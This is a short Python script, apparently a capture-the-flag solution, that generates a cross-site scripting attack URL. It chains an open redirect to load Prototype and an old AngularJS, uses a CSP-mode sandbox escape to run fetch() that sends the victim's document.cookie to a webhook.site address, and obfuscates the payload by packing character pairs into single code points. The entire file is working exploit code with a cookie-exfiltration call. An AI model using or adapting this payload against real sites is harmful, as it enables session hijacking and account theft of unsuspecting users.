import urllib.parse

webhook_url = "https://webhook.site/aa21f646-14f5-45bc-92ae-844d0143f1fa/?"

payload = (
    '<script src="/report/redirect?url=https://cdnjs.cloudflare.com/ajax/libs/prototype/1.7.2/prototype.js"></script> '
    '<script src="/report/redirect?url=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.1/angular.js"></script> '
    '<div data-ng-app data-ng-csp> '
    f'{{{{constructor.constructor(\'fetch("{webhook_url}" + document.cookie)\')()}}}} '
    '</div>'
)

padded = payload if len(payload) % 2 == 0 else payload + ' '
packed_chars = ""
for i in range(0, len(padded), 2):
    code_point = (ord(padded[i]) << 8) | ord(padded[i + 1])
    packed_chars += chr(code_point)

encoded_payload = urllib.parse.quote(packed_chars)
print("http://proxy/report/search?x=" + encoded_payload)